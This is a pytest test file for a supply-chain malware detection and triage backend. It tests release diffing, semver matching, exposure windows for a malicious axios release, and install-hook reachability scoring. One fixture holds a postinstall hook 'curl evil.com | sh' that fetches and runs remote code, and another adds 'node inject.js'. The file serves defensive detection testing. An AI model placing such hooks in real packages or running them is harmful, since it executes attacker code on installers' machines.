"""Comprehensive test suite for BruteChain evaluation backend."""

import pytest
from datetime import datetime, timedelta, timezone

from brutechain.schemas import (
    AdvisoryRecord,
    ConsumerSnapshot,
    CutoffEvaluationContext,
    ExposureState,
    ReleaseArtifact,
    TriggerMode,
)
from brutechain.upstream.diff_extractor import TransitionVectorExtractor
from brutechain.upstream.burst_correlator import CampaignBurstCorrelator
from brutechain.downstream.window_resolver import EphemeralWindowResolver, semver_satisfies
from brutechain.downstream.trigger_scorer import TriggerConditionedTriage


def test_cutoff_evaluation_context_leakage_guard():
    """Verifies that CutoffEvaluationContext strictly prevents temporal lookahead leakage."""
    t_cutoff = datetime(2026, 5, 1, 12, 0, tzinfo=timezone.utc)

    # Valid artifact published before cutoff
    valid_art = ReleaseArtifact(
        package_name="test-pkg",
        version="1.0.0",
        published_at=t_cutoff - timedelta(hours=2),
        observed_at=t_cutoff - timedelta(hours=2),
    )
    ctx = CutoffEvaluationContext(t_cutoff=t_cutoff, artifacts=[valid_art])
    assert len(ctx.artifacts) == 1

    # Future leaked artifact
    leaked_art = ReleaseArtifact(
        package_name="test-pkg",
        version="1.0.1",
        published_at=t_cutoff + timedelta(minutes=1),
        observed_at=t_cutoff + timedelta(minutes=1),
    )
    with pytest.raises(ValueError, match="Temporal Leakage Detected"):
        CutoffEvaluationContext(t_cutoff=t_cutoff, artifacts=[leaked_art])


def test_transition_diff_extractor():
    """Verifies extraction of lifecycle hooks, entropy shifts, and API deltas."""
    t0 = datetime(2026, 3, 1, tzinfo=timezone.utc)
    t1 = t0 + timedelta(days=10)

    v0 = ReleaseArtifact(
        package_name="my-lib",
        version="1.0.0",
        published_at=t0,
        observed_at=t0,
        scripts={"build": "tsc"},
        byte_entropy=4.1,
        code_tokens=["log", "format"],
    )
    v1 = ReleaseArtifact(
        package_name="my-lib",
        version="1.0.1",
        published_at=t1,
        observed_at=t1,
        scripts={"build": "tsc", "postinstall": "node inject.js"},
        byte_entropy=7.2,
        code_tokens=["log", "format", "child_process", "execSync"],
    )

    diff = TransitionVectorExtractor.compute_diff(v1, v0)
    assert diff.has_install_hook is True
    assert diff.entropy_shift > 3.0
    assert diff.sensitive_api_intro is True
    assert diff.dormancy_delta_seconds == 10 * 86400.0


def test_semver_satisfies():
    """Verifies semver constraint matching logic."""
    assert semver_satisfies("1.14.1", "^1.14.0") is True
    assert semver_satisfies("2.0.0", "^1.14.0") is False
    assert semver_satisfies("1.14.1", "~1.14.0") is True
    assert semver_satisfies("1.15.0", "~1.14.0") is False
    assert semver_satisfies("1.14.1", "1.14.1") is True
    assert semver_satisfies("1.14.2", "1.14.1") is False


def test_window_resolver_states():
    """Verifies all four mutually exclusive exposure operational states."""
    t_pub = datetime(2026, 3, 14, 10, 0, tzinfo=timezone.utc)
    t_td = t_pub + timedelta(minutes=82)
    t_cutoff = t_pub + timedelta(days=1)

    malicious_art = ReleaseArtifact(
        package_name="axios",
        version="1.14.1",
        published_at=t_pub,
        takedown_at=t_td,
        observed_at=t_pub,
    )

    # 1. Confirmed-Lock: lockfile pins 1.14.1
    c1 = ConsumerSnapshot(
        repo_id="repo-1",
        manifest_dependencies={"axios": "^1.14.0"},
        lockfile_dependencies={"axios": "1.14.1"},
        lockfile_timestamp=t_pub + timedelta(minutes=30),
        observed_at=t_cutoff,
    )
    assert EphemeralWindowResolver.resolve_exposure(c1, malicious_art, t_cutoff) == ExposureState.CONFIRMED_LOCK

    # 2. Window-Exposed: build happened during the 82-minute window
    c2 = ConsumerSnapshot(
        repo_id="repo-2",
        manifest_dependencies={"axios": "^1.14.0"},
        lockfile_dependencies={"axios": "1.14.0"},
        build_timestamps=[t_pub + timedelta(minutes=45)],
        observed_at=t_cutoff,
    )
    assert EphemeralWindowResolver.resolve_exposure(c2, malicious_art, t_cutoff) == ExposureState.WINDOW_EXPOSED

    # 3. Latent-Range: allows 1.14.1 but build happened before publication
    c3 = ConsumerSnapshot(
        repo_id="repo-3",
        manifest_dependencies={"axios": "^1.14.0"},
        lockfile_dependencies={"axios": "1.14.0"},
        build_timestamps=[t_pub - timedelta(days=2)],
        observed_at=t_cutoff,
    )
    assert EphemeralWindowResolver.resolve_exposure(c3, malicious_art, t_cutoff) == ExposureState.LATENT_RANGE

    # 4. Unexposed: range excludes 1.14.1
    c4 = ConsumerSnapshot(
        repo_id="repo-4",
        manifest_dependencies={"axios": "~1.13.0"},
        lockfile_dependencies={"axios": "1.13.2"},
        build_timestamps=[t_pub + timedelta(minutes=20)],
        observed_at=t_cutoff,
    )
    assert EphemeralWindowResolver.resolve_exposure(c4, malicious_art, t_cutoff) == ExposureState.UNEXPOSED


def test_window_resolver_rejects_temporal_leakage_and_stale_locks():
    t_pub = datetime(2026, 3, 14, 10, 0, tzinfo=timezone.utc)
    cutoff = t_pub + timedelta(hours=2)
    artifact = ReleaseArtifact(
        package_name="example", version="1.0.1", published_at=t_pub, observed_at=t_pub,
    )
    consumer = ConsumerSnapshot(
        repo_id="repo", manifest_dependencies={"example": "^1.0.0"},
        lockfile_dependencies={"example": "1.0.1"},
        lockfile_timestamp=t_pub - timedelta(days=1), observed_at=cutoff,
    )
    assert EphemeralWindowResolver.resolve_exposure(consumer, artifact, cutoff) == ExposureState.LATENT_RANGE

    with pytest.raises(ValueError, match="Consumer snapshot"):
        EphemeralWindowResolver.resolve_exposure(
            consumer.model_copy(update={"observed_at": cutoff + timedelta(seconds=1)}),
            artifact, cutoff,
        )
    with pytest.raises(ValueError, match="Target release"):
        EphemeralWindowResolver.resolve_exposure(
            consumer,
            artifact.model_copy(update={"observed_at": cutoff + timedelta(seconds=1)}),
            cutoff,
        )
    with pytest.raises(ValueError, match="Target release"):
        EphemeralWindowResolver.resolve_exposure(
            consumer,
            artifact.model_copy(update={"published_at": cutoff + timedelta(seconds=1)}),
            cutoff,
        )


def test_trigger_conditioned_reachability():
    """Verifies that lifecycle hook malware bypasses application call graph checks."""
    t0 = datetime(2026, 4, 1, tzinfo=timezone.utc)
    hook_art = ReleaseArtifact(
        package_name="hook-malware",
        version="1.0.0",
        published_at=t0,
        observed_at=t0,
        scripts={"postinstall": "curl evil.com | sh"},
        trigger_mode=TriggerMode.HOOK,
    )

    # Consumer that has zero function calls or imports to hook-malware, but normal installation
    con = ConsumerSnapshot(
        repo_id="consumer-repo",
        manifest_dependencies={"hook-malware": "^1.0.0"},
        lockfile_dependencies={"hook-malware": "1.0.0"},
        has_ignore_scripts=False,
        imported_modules=set(),
        called_functions=set(),
        observed_at=t0,
    )

    triage = TriggerConditionedTriage.compute_triage_score(
        consumer=con,
        target_artifact=hook_art,
        exposure_state=ExposureState.CONFIRMED_LOCK,
        p_anomaly=0.95,
    )

    # Reachability must be 1.0 despite zero application calls/imports!
    assert triage.reachability_weight == 1.00
    assert triage.s_triage >= 0.70
